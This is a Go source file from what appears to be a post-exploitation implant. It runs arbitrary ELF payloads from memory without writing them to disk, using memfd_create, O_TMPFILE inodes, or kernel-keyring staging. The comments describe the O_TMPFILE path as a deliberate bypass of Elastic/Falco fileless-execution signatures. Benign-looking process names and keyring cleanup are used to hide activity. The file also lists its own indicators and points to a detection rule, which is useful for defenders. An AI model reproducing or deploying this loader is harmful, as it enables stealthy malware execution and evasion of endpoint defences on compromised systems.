//go:build linux

package command

import (
	"bytes"
	"context"
	"fmt"
	"os"
	"os/exec"
	"strings"

	"golang.org/x/sys/unix"
)

// reflectTmpDirs are the candidate directories for the O_TMPFILE anonymous
// inode used by the "tmpfile"/"keyring" methods, tried in order. The first two
// are REAL, persistent filesystems: their st_dev is NOT the tmpfs 00:0N a memfd
// lives on — which is the entire point of MatheuZSecurity's Elastic/Falco
// memfd-signature bypass. /proc/<pid>/exe then resolves to "<mnt>/#<inode>
// (deleted)", never "memfd:… (deleted)". /dev/shm is a last-resort tmpfs
// fallback: still fileless, but its device number is close to a memfd's, so it
// is tried last.
var reflectTmpDirs = []string{"/tmp", "/var/tmp", "/dev/shm"}

// reflectiveExec runs a COMPLETE ELF image straight from memory — fileless
// reflective code loading (MITRE ATT&CK T1620). The payload bytes are written
// into an anonymous in-memory file (memfd_create) and executed from there; they
// NEVER touch the target's disk. It is the pure-Go, cgo-free full-binary
// counterpart to the in-process BOF object loader (pkg/bof):
//
//	pkg/bof (quieter):  loads a relocatable .o INTO the rascal process, no
//	                    execve, no child — but needs `linux && cgo` and a
//	                    purpose-built BOF object.
//	reflectiveExec:     runs ANY full ELF in a fresh child, works on EVERY Linux
//	                    build (raw memfd_create syscall + os/exec, no cgo, no
//	                    libc assumption — glibc or musl), but is LOUDER (see the
//	                    honesty note below).
//
// MECHANISM: memfd_create → write ELF → exec the anonymous inode via
// /proc/self/fd/N (ExtraFiles pins it at a deterministic child fd). The rascal
// parent survives (it does NOT replace its own image); stdout/stderr are
// captured with the same 30s / 1 MiB caps and process-group kill-on-timeout as
// DirectExec/ShellCommand.
//
// QUIETER-WITHIN-REFLECTIVE: the memfd is given a caller-chosen benign name and
// argv[0] is set to what the payload should see, so `ps`/argv attribution is
// controllable. Regions are anonymous RAM, nothing is dropped.
//
// HONESTY (the un-hideable IOCs, all live-verified in a linux/arm64 container):
//  1. /proc/<pid>/exe resolves to `memfd:<name> (deleted)` — the defining,
//     un-hideable signal of memfd exec, fully visible to any kernel/eBPF sensor.
//  2. This variant execs via /proc/self/fd/N, so an execve with that literal
//     path string is also logged (auditd).
//  3. comm ends up as the fd NUMBER (e.g. "3"), NOT the benign memfd name,
//     because the kernel derives comm from the basename of the exec path
//     (/proc/self/fd/3 → "3"). A task whose comm is a bare integer is itself
//     anomalous. argv[0] and the memfd name ARE caller-controlled (they show in
//     `ps`/maps and /proc/<pid>/exe), but comm is not — a tracked rest-gap.
//
// The sibling loader's execveat(AT_EMPTY_PATH) both drops the path string (#2)
// and lets comm inherit the memfd name (#3), but it REPLACES the current image —
// impossible for a surviving agent without an extra fork+execveat (Go's os/exec
// has no execveat; doing it by hand is the tracked stealth rest-gap). Paired
// detection ships at detection/sigma/reflective_memfd_exec.yml. This is fileless
// delivery, NOT invisibility — choose `run --bof` when process-creation telemetry
// matters more than keeping the payload off disk.
//
// method selects how the anonymous backing inode is obtained (see reflectBacking
// / keyringStage). "" and "memfd" are the historic default; "tmpfile" is the
// O_TMPFILE Elastic-bypass / Linux-ghosting path; "keyring" stages the payload
// through the kernel keyring first, then execs from an O_TMPFILE backing.
func reflectiveExec(ctx context.Context, elf []byte, argv []string, name, method string) (string, error) {
	if len(elf) < 4 || !bytes.Equal(elf[:4], []byte{0x7f, 'E', 'L', 'F'}) {
		return "", fmt.Errorf("reflect: payload is not an ELF image (bad magic)")
	}
	if len(argv) == 0 || argv[0] == "" {
		return "", fmt.Errorf("reflect: empty argv")
	}
	switch method {
	case "", "memfd":
		method = "memfd"
	case "tmpfile", "keyring":
		// handled by reflectBacking / keyringStage below
	default:
		return "", fmt.Errorf("reflect: unknown method %q (want memfd|tmpfile|keyring)", method)
	}

	// "keyring": stash the payload in the kernel session keyring (drop-free,
	// fd-free, revocable payload-at-rest), read it straight back, then fall
	// through to an O_TMPFILE backing for execution. See keyringStage's honesty
	// note for why the blog's no-execve userland-exec is a tracked rest-gap here.
	if method == "keyring" {
		staged, err := keyringStage(elf, name)
		if err != nil {
			return "", err
		}
		elf = staged
	}

	// Obtain an anonymous, disk-free backing file for the image, ready to exec
	// (read-only where the kernel's deny-write-on-exec would otherwise ETXTBSY).
	f, err := reflectBacking(method, name, elf)
	if err != nil {
		return "", err
	}
	defer f.Close() // takes ownership of the fd

	// Cap runtime so a hung payload cannot pin the rascal forever.
	execCtx, cancel := context.WithTimeout(ctx, ExecTimeout)
	defer cancel()

	// Execute the anonymous inode fileless. ExtraFiles places our backing fd at
	// child fd 3 (3 + index) with CLOEXEC cleared, so /proc/self/fd/3 resolves to
	// the in-memory/anonymous ELF at execve time. The image never touches disk.
	cmd := exec.CommandContext(execCtx, "/proc/self/fd/3", argv[1:]...)
	cmd.Args = append([]string{argv[0]}, argv[1:]...) // argv[0] as the payload sees it
	cmd.ExtraFiles = []*os.File{f}
	applyProcGroup(cmd) // own group + kill-the-group on timeout

	var stdout, stderr bytes.Buffer
	cmd.Stdout = &limitWriter{buf: &stdout, n: MaxOutputSize}
	cmd.Stderr = &limitWriter{buf: &stderr, n: MaxOutputSize}

	runErr := cmd.Run()

	// Combine stdout + stderr (mirrors DirectExec).
	output := stdout.String()
	if errOut := stderr.String(); errOut != "" {
		if output != "" {
			output += "\n"
		}
		output += errOut
	}
	output = strings.TrimSpace(output)

	if execCtx.Err() == context.DeadlineExceeded {
		output = fmt.Sprintf("[killed: exceeded %s timeout]\n%s", ExecTimeout, output)
		return output, execCtx.Err()
	}
	if stdout.Len() >= MaxOutputSize || stderr.Len() >= MaxOutputSize {
		output += "\n[truncated: output exceeded 1MB limit]"
	}
	if runErr != nil && output == "" {
		output = runErr.Error()
	}
	return output, runErr
}

// reflectBacking returns an anonymous, backed-by-nothing file that holds elf and
// is safe to hand to execve via /proc/self/fd. The methods differ ONLY in where
// that anonymous inode lives — the exec harness in reflectiveExec is identical:
//
//	memfd   : memfd_create → tmpfs (device 00:0N); /proc/<pid>/exe = "memfd:<name> (deleted)".
//	          The classic path — but "memfd:" + the tmpfs device is exactly what
//	          Elastic/Falco fileless-exec rules signature on.
//	tmpfile : open(dir, O_TMPFILE) → an unlinked inode on a REAL filesystem;
//	          /proc/<pid>/exe = "<mnt>/#<inode> (deleted)" — no "memfd:" prefix,
//	          a real st_dev, and the exec is an ordinary open()+execve, not
//	          memfd_create(2) (syscall 319). This is MatheuZSecurity's Elastic
//	          memfd-signature bypass and the Linux analogue of process ghosting:
//	          the image is delete-pending / nameless the instant it exists.
//	keyring : identical O_TMPFILE backing; the bytes were staged through the
//	          kernel keyring first (see keyringStage).
func reflectBacking(method, name string, elf []byte) (*os.File, error) {
	if method == "memfd" {
		// MFD_CLOEXEC is safe: os/exec pins the fd into the child via ExtraFiles
		// (dup2 clears CLOEXEC on the child fd), so /proc/self/fd/3 still resolves
		// at execve time. A memfd is exempt from deny-write-on-exec, so an O_RDWR
		// memfd execs fine without the read-only reopen the O_TMPFILE path needs.
		fd, err := unix.MemfdCreate(name, unix.MFD_CLOEXEC)
		if err != nil {
			return nil, fmt.Errorf("reflect: memfd_create: %w", err)
		}
		f := os.NewFile(uintptr(fd), name)
		if _, err := f.Write(elf); err != nil {
			f.Close()
			return nil, fmt.Errorf("reflect: write memfd: %w", err)
		}
		return f, nil
	}

	// tmpfile / keyring: an O_TMPFILE anonymous inode on the first writable
	// candidate filesystem. O_TMPFILE (kernel ≥3.11) creates a nameless inode
	// with an nlink of 0 — nothing to unlink, nothing resolvable on the fs.
	var (
		wfd     int
		usedDir string
		openErr error = unix.EINVAL
	)
	for _, dir := range reflectTmpDirs {
		fd, err := unix.Open(dir, unix.O_TMPFILE|unix.O_RDWR|unix.O_CLOEXEC, 0o700)
		if err == nil {
			wfd, usedDir, openErr = fd, dir, nil
			break
		}
		openErr = err
	}
	if openErr != nil {
		return nil, fmt.Errorf("reflect: O_TMPFILE in %v failed (need a writable fs on a kernel ≥3.11): %w", reflectTmpDirs, openErr)
	}
	wf := os.NewFile(uintptr(wfd), name)
	if _, err := wf.Write(elf); err != nil {
		wf.Close()
		return nil, fmt.Errorf("reflect: write O_TMPFILE (%s): %w", usedDir, err)
	}
	// The kernel refuses to execve a file that still has a writable fd open
	// (ETXTBSY / deny-write-on-exec). Re-open the same nameless inode read-only
	// through its /proc/self/fd magic link, then drop the writable fd so its
	// i_writecount falls to zero and exec is permitted.
	rofd, err := unix.Open(fmt.Sprintf("/proc/self/fd/%d", wfd), unix.O_RDONLY|unix.O_CLOEXEC, 0)
	wf.Close()
	if err != nil {
		return nil, fmt.Errorf("reflect: reopen O_TMPFILE read-only (%s): %w", usedDir, err)
	}
	return os.NewFile(uintptr(rofd), name), nil
}

// keyringStage implements the staging half of MatheuZSecurity's kernel-keyring
// fileless-exec technique. It stashes the ELF as a "user" key in the calling
// process's SESSION keyring — the payload then exists ONLY in the kernel's key
// slab: no file, no fd, no mapping the target can enumerate — reads it straight
// back, and immediately revokes + unlinks the key so it does not linger for
// `keyctl show`.
//
// HONESTY (tracked rest-gap): the blog's technique goes on to do a full
// USERLAND-EXEC — manually mmap()ing the PT_LOAD segments, building a fresh
// stack/auxv and JMP-ing to e_entry, so NO execve/execveat is ever issued and
// the payload runs with no exec syscall at all. That is unsafe from inside a
// live, multi-threaded Go runtime (the GC, other M's and signal handlers share
// the very address space you would overwrite); it belongs in a single-threaded
// C loader (a follow-up mirroring the sibling reflective-ELF loader). What this
// Go path delivers is the drop-free, fd-free, revocable PAYLOAD-AT-REST staging;
// execution then falls through to the O_TMPFILE backing — still fileless, but a
// visible execve, unlike the pure userland-exec.
//
// LIMITS (verified live on 6.8): a single "user"-type key caps its payload at
// 32 767 bytes (32 768 → EINVAL); larger payloads (up to ~1 MiB) require the
// "big_key" type, which needs CONFIG_BIG_KEYS and a working shmem backing (absent
// → ENODEV). Everything is additionally bounded by the per-user keyring quota
// (default 20 000 B for non-root, 25 MiB for root). A multi-MB binary therefore
// CANNOT be keyring-staged — this method suits small stagers/shellcode-ELFs, and
// the honest ceiling error says so. keyringStage picks the type by size.
func keyringStage(elf []byte, desc string) ([]byte, error) {
	if desc == "" {
		desc = "_ino" // benign, generic key description
	}
	keyType := "user"
	if len(elf) > 32767 {
		keyType = "big_key" // needs CONFIG_BIG_KEYS; up to ~1 MiB
	}
	key, err := unix.AddKey(keyType, desc, elf, unix.KEY_SPEC_SESSION_KEYRING)
	if err != nil {
		return nil, fmt.Errorf("reflect: keyring add_key type=%q (payload %d B; \"user\"≤32767 B, \"big_key\"≤~1 MiB w/ CONFIG_BIG_KEYS, quota 20 KB/25 MiB non-root/root): %w", keyType, len(elf), err)
	}
	// Read the value straight back out of the kernel slab.
	buf := make([]byte, len(elf))
	n, rerr := unix.KeyctlBuffer(unix.KEYCTL_READ, key, buf, 0)
	// Whatever happens, do not leave the payload sitting in the keyring.
	_, _ = unix.KeyctlInt(unix.KEYCTL_REVOKE, key, 0, 0, 0)
	_, _ = unix.KeyctlInt(unix.KEYCTL_UNLINK, key, unix.KEY_SPEC_SESSION_KEYRING, 0, 0)
	if rerr != nil {
		return nil, fmt.Errorf("reflect: keyring KEYCTL_READ: %w", rerr)
	}
	if n != len(elf) {
		return nil, fmt.Errorf("reflect: keyring readback truncated (%d/%d B)", n, len(elf))
	}
	return buf[:n], nil
}
